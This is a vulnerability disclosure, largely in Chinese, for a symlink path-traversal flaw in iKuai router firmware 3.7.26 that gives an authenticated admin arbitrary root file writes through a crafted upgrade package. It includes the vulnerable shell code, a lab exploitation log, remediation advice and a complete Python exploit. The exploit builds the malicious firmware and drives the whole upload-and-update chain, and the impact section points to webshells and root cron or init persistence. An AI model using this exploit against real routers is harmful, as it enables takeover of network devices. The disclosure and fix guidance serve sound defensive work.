# iKuai 3.7.26 — upgrade tar symlink path traversal, arbitrary file write (CAN-2026-2044058)

**MITRE CAN:** CAN-2026-2044058
**Evidence date:** 2026-12-12 (mirror)  
**Status:** CVE ID requested via MITRE CNA-LR; this page is the durable evidence mirror.  
**Contact:** waterhunter2000@gmail.com

---

## Finding writeup

```
# iKuai 路由系统 3.7.26 升级包 tar symlink 穿越 → root 任意文件写（CWE-59/22）

- **产品**：iKuai 路由系统（iKuai8）x86_64
- **版本**：3.7.26 Build202609111743
- **类型**：认证后（admin）→ root 任意文件写；`tar -zxf` 不校验条目路径与符号链接
- **CWE-59 / CWE-22**；CVSS 3.1：**7.2**（AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H）
- **发现日期**：2026-11-19（与 finding01 独立根因，修一不修二）
- **状态**：运行时实证

---

## 1. 一句话

`upgrade` 的 `update_file` → `__upgrade_dpi` 对攻击者提供的 tar.gz 直接
`tar -zxf $UPDATE_DIR/firmware.bin -C $UPDATE_DIR/tmp/`。tar 条目里的软链接
（`link -> ../../../../usr/ikuai/www`）+ 紧随其后的文件条目（`link/x`）会让
busybox tar **顺着软链接写到目标目录**（`../` 直接被剥离，但 symlink 不剥离），
= root 任意文件写。写入的文件实测 `root:root 644`。

## 2. 链路

```
POST /Action/upload                       # 任意内容，字段名=文件名
POST /Action/call {"func_name":"upgrade","action":"parse_file","param":{"filename":"t.bin"}}
   └─ __parse_file  → 校验通过（md5/sha256/length 自洽）→ /tmp/iktmp/upgrade/firmware.bin
POST /Action/call {"func_name":"upgrade","action":"update_file","param":{}}
   └─ . fileinfo → ${UPGRADE_FIRMWARE[firmwareid]} = __upgrade_dpi (firmwareid=20001)
        ├─ tar -zxf /tmp/iktmp/upgrade/firmware.bin -C /tmp/iktmp/upgrade/tmp/
        │    ├─ 条目1: symlink "link" -> "../../../../usr/ikuai/www"
        │    ├─ 条目2: file   "link/<marker>"            ← 顺着软链写到 /usr/ikuai/www/
        │    └─ 条目3: "autoconf"（满足后续检查，让函数返回 Success）
        └─ ls -l 结果: -rw-r--r-- 1 root root /usr/ikuai/www/<marker>
```

## 3. 关键代码（RAM carve 原文）

```sh
__upgrade_dpi()
{
	mkdir -p $UPDATE_DIR/tmp
	if ! tar -zxf $UPDATE_DIR/firmware.bin -C $UPDATE_DIR/tmp/ >/dev/null 2>&1 ;then
		Iecho i18n_upgrade_unknown_file
		return 1
	fi
	...
```

`update_file()`：

```sh
update_file()
{
	if [ -f "$UPDATE_DIR/fileinfo" ];then
		$LOCK
		. $UPDATE_DIR/fileinfo
		${UPGRADE_FIRMWARE[firmwareid]}
		...
```

## 4. 运行时实证（2026-11-19 07:59 CST）

marker = `sl_764296.txt`（一次性随机）

| 步骤 | 结果 |
|---|---|
| GET /sl_764296.txt（基线） | **404** |
| parse_file（含 symlink 的升级包） | `{"Result":30000,"ErrMsg":"Success"}` |
| update_file | `{"Result":30000,"ErrMsg":"Success"}` |
| GET /sl_764296.txt | **200 · SYMLINK-TRAVERSAL-WRITE** |
| `ls -l` / `stat`（用 finding01 的 RCE 读取） | `-rw-r--r-- 1 root root 24 ... sl_764296.txt` / `root:root 644` |

- 对照：不含 symlink 的普通 tar（含 `../` 条目）→ 返回 Success 但 marker 404（`../` 被 tar 剥离）→ 证明是 symlink 环节而非 `../`。
- tar 格式：USTAR（PAX 被 busybox 拒）；`autoconf` 条目用于让函数走完流程。

## 5. 影响

- root 任意文件写：可写 `/usr/ikuai/www`（webshell）、`/etc/init.d/*`（开机 root 执行）、`/etc/crontabs/root` 等
- 与 finding01 完全独立：修 fileinfo 转义不会修这个（需要 `tar --no-same-owner`/`--no-overwrite-dir`/校验条目或 `-C` 后用 `find` 校验）

## 6. 修复建议

1. 解包前用 `tar -tzf` 列出条目，拒绝含 `..`、绝对路径、symlink/hardlink 的包
2. 使用 `tar --no-same-owner --no-same-permissions` 并在解包后 `find -type l` 校验
3. 解包到全新目录并 `set -o noclobber`，或用 `unsquashfs`/白名单解包器

## 7. 文件

- `fw_tar_symlink.bin` — 实证用升级包（338 字节）
- `fw_ownerproof.bin` — 用 finding01 的 RCE 读取文件属主的包（217 字节）
- `code_fileinfo.txt`、`code_ac_server_eval.txt` — 相关脚本原文（RAM carve）
```

## Runtime PoC evidence

```
iKuai 3.7.26 Build202609111743 — 升级包 tar symlink 穿越 → root 任意文件写
=====================================================================
采集：2026-11-19 07:59 CST（本地 QEMU 靶机 192.168.215.2:19080，admin/admin）

--- 基线 ---
GET /sl_764296.txt -> 404

--- 升级包（fw_tar_symlink.bin, USTAR tar.gz in body）---
tar entries:
  link                      SYMTYPE -> ../../../../usr/ikuai/www
  link/sl_764296.txt        file "SYMLINK-TRAVERSAL-WRITE\n"
  autoconf                  file "300070022 app.dat\n"
header JSON:
  {"firmwareid":"20001","md5":"<body md5>","sha256":"<body sha256[0:32]>","length":"<body len>","version":"3.7.26"}

--- 请求链 ---
POST /Action/call {"func_name":"upgrade","action":"clean_file","param":{}}      -> Success
POST /Action/upload (field=t5.bin)                                             -> Success
POST /Action/call {"func_name":"upgrade","action":"parse_file","param":{"filename":"t5.bin"}}
  -> {"Result":30000,"ErrMsg":"Success"}
POST /Action/call {"func_name":"upgrade","action":"update_file","param":{}}
  -> {"Result":30000,"ErrMsg":"Success"}

--- 结果 ---
GET /sl_764296.txt -> 200
  SYMLINK-TRAVERSAL-WRITE

--- 属主证明（用 finding01 的 JSON 注入执行命令读取）---
GET /owner_proof.txt ->
  uid=0(root) gid=0(root) groups=0(root)
  -rw-r--r--    1 root     root            24 Jan  1  1970 /usr/ikuai/www/sl_764296.txt
  root:root 644

--- 对照（负结果，证明是 symlink 而非 ../）---
普通 tar（条目名 "../../../../usr/ikuai/www/tar_pwn.txt" + autoconf）
update_file -> Success，GET /tar_pwn.txt -> 404（../ 被 busybox tar 剥离）
```

## PoC script

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
iKuai (iKuai8) 3.7.26 - authenticated root arbitrary file write
tar symlink traversal in __upgrade_dpi (update_file action)

Chain:
  login -> clean_file -> upload(firmware with tar.gz body) -> parse_file -> update_file
  tar extracts "link -> ../../../../usr/ikuai/www" then "link/<name>" through the symlink.

Stdlib only. Authorized testing only.
"""
import argparse, hashlib, io, json, struct, sys, tarfile, zlib, urllib.request, urllib.parse, http.cookiejar, ipaddress, random

def build(target_rel, content=b"SYMLINK-TRAVERSAL-WRITE\n"):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz", format=tarfile.USTAR_FORMAT) as t:
        s = tarfile.TarInfo("link"); s.type = tarfile.SYMTYPE; s.linkname = "../../../../" + target_rel.rsplit("/",1)[0]
        t.addfile(s)
        ti = tarfile.TarInfo("link/" + target_rel.rsplit("/",1)[1]); ti.size = len(content)
        t.addfile(ti, io.BytesIO(content))
        ti2 = tarfile.TarInfo("autoconf"); d2 = b"300070022 app.dat\n"; ti2.size = len(d2)
        t.addfile(ti2, io.BytesIO(d2))
    body = buf.getvalue()
    obj = {"firmwareid":"20001","md5":hashlib.md5(body).hexdigest(),
           "sha256":hashlib.sha256(body).hexdigest()[:32],"length":str(len(body)),"version":"3.7.26"}
    j = json.dumps(obj, separators=(",",":")).encode()
    co = zlib.compressobj(9, zlib.DEFLATED, -15); raw = co.compress(j)+co.flush()
    hdr = raw + struct.pack("<II", zlib.crc32(j)&0xffffffff, len(j))
    return struct.pack(">I", len(hdr)) + hdr + body

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--user", default="admin"); ap.add_argument("--password", default="admin")
    ap.add_argument("--write", default="usr/ikuai/www/poc_marker.txt", help="path relative to / (must start with a dir)")
    ap.add_argument("--authorized", action="store_true")
    a = ap.parse_args()
    host = urllib.parse.urlparse(a.target).hostname or ""
    try:
        priv = ipaddress.ip_address(host).is_private or ipaddress.ip_address(host).is_loopback
    except ValueError:
        priv = host == "localhost"
    if not priv and not a.authorized:
        print("[!] public target; pass --authorized with written permission", file=sys.stderr); return 2
    fw = build(a.write); name = "upd_%s.bin" % random.randrange(16**6)
    jar = http.cookiejar.CookieJar(); op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    def post(path, data, ctype):
        r = urllib.request.Request(a.target.rstrip("/")+path, data=data, method="POST")
        r.add_header("Content-Type", ctype)
        return op.open(r, timeout=20).read().decode("utf-8","replace")
    def call(fn, act, param):
        return post("/Action/call", json.dumps({"func_name":fn,"action":act,"param":param}).encode(), "application/json")
    print("[1]", post("/Action/login", json.dumps({"username":a.user,"passwd":hashlib.md5(a.password.encode()).hexdigest(),"remember":False}).encode(), "application/json").strip())
    print("[2]", call("upgrade","clean_file",{}).strip())
    b = "----ik"+str(random.randrange(10**12))
    mp = ("--%s\r\nContent-Disposition: form-data; name=\"%s\"; filename=\"%s\"\r\nContent-Type: application/octet-stream\r\n\r\n" % (b,name,name)).encode()+fw+("\r\n--%s--\r\n"%b).encode()
    print("[3]", post("/Action/upload", mp, "multipart/form-data; boundary="+b).strip())
    print("[4]", call("upgrade","parse_file",{"filename":name}).strip())
    print("[5]", call("upgrade","update_file",{}).strip())
    url = a.target.rstrip("/")+"/"+a.write.rsplit("/",1)[1]
    print("[6] verify:", url)
    return 0

if __name__ == "__main__":
    sys.exit(main())
```
